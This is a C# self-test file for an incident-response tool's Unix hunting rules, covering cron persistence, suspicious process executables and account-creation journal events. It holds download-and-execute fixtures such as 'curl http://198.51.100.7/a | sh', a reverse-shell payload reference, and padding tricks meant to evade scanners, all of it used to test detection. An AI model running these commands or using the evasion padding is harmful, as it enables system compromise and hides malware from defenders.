#if INCLUDE_TESTS
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using IR_Collect.Analysis;
using IR_Collect.Analysis.Correlation;
using IR_Collect.Analysis.Correlation.Normalizers;
namespace IR_Collect.Tests
{
    public static partial class IRCollectSelfTests
    {
        private static bool R5Periodic(string name, string body, string expected, string detail)
        {
            string root = R3Folder();
            try
            {
                R3Write(root, "[root]/etc/cron.daily/" + name, body);
                UacPersistenceDeriver.DeriveInto(root, root, new List<string>());
                string csv = Path.Combine(root, ArtifactNames.UacPersistenceCsv);
                var facts = UacPersistenceNormalizer.ToFacts(csv);
                var hunt = R3Hunt(facts);
                if (facts.Count != 1 || new FileInfo(csv).Length > 20000) return false;
                if (detail != null && !facts[0].Details.Contains(detail)) return false;
                if (expected == null) return !hunt.RuleMatches.Any(m => m.Id.StartsWith("GH-UNIX-PERSIST-"));
                return R3Has(hunt, expected, expected.EndsWith("002") ? "Medium" : "High") &&
                    hunt.HypothesisTemplates.Any(h => h.Id == expected.Replace("GH-UNIX", "GH-HYP-UNIX")) &&
                    !(expected.EndsWith("001") && hunt.RuleMatches.Any(m => m.Id == "GH-UNIX-PERSIST-002"));
            }
            finally { TryDeleteDir(root); }
        }
        private static bool UnixR5_periodic_authorized_keys_bounded()
        {
            return R5Periodic("authorized_keys", new string('#', 21 * 1024 * 1024) + "\n" + R4Shell,
                "GH-UNIX-PERSIST-002", "body_scan_incomplete=1");
        }
        private static bool UnixR5_periodic_authorized_keys_shell()
        {
            return R5Periodic("authorized_keys", R4Shell, "GH-UNIX-PERSIST-001", "body_category=reverse-shell");
        }
        private static bool UnixR5_periodic_comment_continuation()
        {
            return R5Periodic("commentcont", "#!/bin/sh\n# harmless note \\\n" + R4Shell, "GH-UNIX-PERSIST-001", "body_line=3");
        }
        private static bool UnixR5_periodic_control_padding()
        {
            return R5Periodic("ctrlpad", "#!/bin/sh\n#" + new string('\x01', 9000) + "\n" + R4Shell, "GH-UNIX-PERSIST-001", "body_binary_like=1");
        }
        private static bool UnixR5_periodic_bigpad_coverage()
        {
            return R5Periodic("bigpad", string.Concat(Enumerable.Repeat("#" + new string('x', 110) + "\n", 10000)) + R4Shell, "GH-UNIX-PERSIST-002", "body_scan_incomplete=1");
        }
        private static bool UnixR5_periodic_controls()
        {
            return R5Periodic("eightcont", string.Concat(Enumerable.Repeat("true \\\n", 8)) + R4Shell, "GH-UNIX-PERSIST-001", "body_scan_incomplete=1") &&
                R5Periodic("ctl", R4Shell, "GH-UNIX-PERSIST-001", null) && R5Periodic(".placeholder", R4Shell, null, null) &&
                R5Periodic("tabsep", "#!/bin/sh\ncurl -s http://198.51.100.7/a |\tsh\n", "GH-UNIX-PERSIST-001", null);
        }
        private static bool UnixR5_pipe_whitespace()
        {
            return new[] { "curl http://198.51.100.7/a |\tsh", "curl http://198.51.100.7/a | \t bash" }
                .All(s => GuidedHuntPack.MatchSuspiciousUnixCommand(s) == "download-exec") &&
                GuidedHuntPack.MatchSuspiciousUnixCommand("curl http://198.51.100.7/a |\tsha256sum") == null;
        }
        private static bool UnixR5_cwd_conflict_preserves_exe_high()
        {
            string root = R3Folder();
            try
            {
                R3Write(root, "live_response/process/running_processes_full_paths.txt", "/proc/4321/exe -> /tmp/.m/miner (deleted)\n");
                R3Write(root, "live_response/process/ls_-l_proc_pid_cwd.txt", "/proc/1000/cwd -> /home/bob/a\n/proc/4321/cwd -> /home/bob\n/proc/4321/cwd -> /tmp/.m\n");
                var facts = R3Links(root, new List<string>());
                var hunt = R3Hunt(facts);
                var conflict = hunt.RuleMatches.Single(m => m.Id == "GH-UNIX-PROC-CONFLICT-001");
                return R3Has(hunt, "GH-UNIX-PROC-002", "High") && conflict.Summary.Contains("/home/bob") &&
                    !conflict.Summary.Contains("miner") && !hunt.RuleMatches.Any(m => m.Id == "GH-UNIX-PROC-003") &&
                    facts.Any(f => f.Action == "ProcessExeLink" && f.Details.Contains("exe_conflict=0") && f.Details.Contains("cwd_conflict=1"));
            }
            finally { TryDeleteDir(root); }
        }
        private static bool UnixR5_exe_conflict_only_gates_exe()
        {
            string root = R3Folder();
            try
            {
                R3Write(root, "live_response/process/running_processes_full_paths.txt", "/proc/7/exe -> /usr/bin/tool\n/proc/7/exe -> /tmp/forged (deleted)\n");
                R3Write(root, "live_response/process/ls_-l_proc_pid_cwd.txt", "/proc/7/cwd -> /tmp\n");
                var hunt = R3Hunt(R3Links(root, new List<string>()));
                return R3Has(hunt, "GH-UNIX-PROC-CONFLICT-001", "Medium") && R3Has(hunt, "GH-UNIX-PROC-003", "Medium") &&
                    !hunt.RuleMatches.Any(m => m.Id == "GH-UNIX-PROC-002" || m.Severity == "High");
            }
            finally { TryDeleteDir(root); }
        }
        private static bool UnixR5_decoys_retain_real_exe()
        {
            string root = R3Folder();
            try
            {
                string text = string.Concat(Enumerable.Range(1, 4).Select(i => "/proc/4321/exe -> /tmp/decoy" + i + " (deleted)\n"));
                text += "/proc/4321/exe -> /usr/local/lib/realminer (deleted)\n";
                R3Write(root, "live_response/process/running_processes_full_paths.txt", text);
                var hunt = R3Hunt(R3Links(root, new List<string>()));
                return File.ReadAllText(Path.Combine(root, ArtifactNames.UacProcessLinksCsv)).Contains("/usr/local/lib/realminer") &&
                    hunt.RuleMatches.Any(m => m.Id == "GH-UNIX-PROC-CONFLICT-001" && m.Summary.Contains("(+2 more candidates)"));
            }
            finally { TryDeleteDir(root); }
        }
        private static bool UnixR5_account_trust_negatives_and_positives()
        {
            string[] ids = { "useradd", "adduser", "adduser", "useradd", "usermod", "useradd" };
            string[] exes = { "/usr/bin/perl", "/tmp/perl5", "/usr/bin/perl5.36.0", "/tmp/useradd", "", "/usr/sbin/useradd" };
            for (int i = 0; i < ids.Length; i++)
            {
                Fact f = CreateFact("r5acct" + i, DateTime.MinValue, "UacJournalEvent", "JournalAccountChange",
                    "User", "uid:0", "JournalExe", exes[i], "JournalComm", ids[i], "Transport", i == 5 ? "stdout" : "syslog");
                f.Details = "identifier=" + ids[i];
                if (!R3Has(R3Hunt(new List<Fact> { f }), "GH-UNIX-ACCT-003", i == 2 || i == 4 ? "Medium" : "Low")) return false;
            }
            return true;
        }
        private static bool UnixR5_account_real_journal_intake()
        {
            // Keep the derived workspace and atomic-write names within Win7 MAX_PATH.
            string root = Path.Combine(Path.GetTempPath(), "j" + Guid.NewGuid().ToString("N").Substring(0, 8));
            R3Write(root, "uac.log", "UAC version: 3.1.0\nOperating system: linux\n");
            try
            {
                var entry = new SyntheticJournalWriter.EntrySpec { Seqnum = 1, RealtimeUsec = 1780000000000000UL };
                entry.Fields["SYSLOG_IDENTIFIER"] = "useradd";
                entry.Fields["MESSAGE"] = "new user: name=testuser, UID=1001, GID=1001, home=/home/testuser, shell=/bin/sh";
                entry.Fields["_UID"] = "0";
                entry.Fields["_COMM"] = "useradd";
                entry.Fields["_EXE"] = "/usr/sbin/useradd";
                entry.Fields["_TRANSPORT"] = "syslog";
                string path = Path.Combine(root, "[root]/var/log/journal/ab/system.journal");
                Directory.CreateDirectory(Path.GetDirectoryName(path));
                File.WriteAllBytes(path, SyntheticJournalWriter.BuildRegular(new[] { entry }, entry.RealtimeUsec));
                CaseData c = CaseManager.LoadCaseFromFolder(root);
                c.FactStore = FactStore.BuildFromCase(c);
                if (!R3Has(GuidedHuntPack.Evaluate(c, true), "GH-UNIX-ACCT-003", "Medium"))
                    throw new InvalidOperationException(string.Join(" | ", c.LoadWarnings.ToArray()) + " FACTS " +
                        string.Join(" | ", c.FactStore.Facts.Select(f => f.Source + ":" + f.Action + ":" + f.Details).ToArray()));
                return true;
            }
            finally { TryDeleteDir(root); }
        }
    }
}
#endif
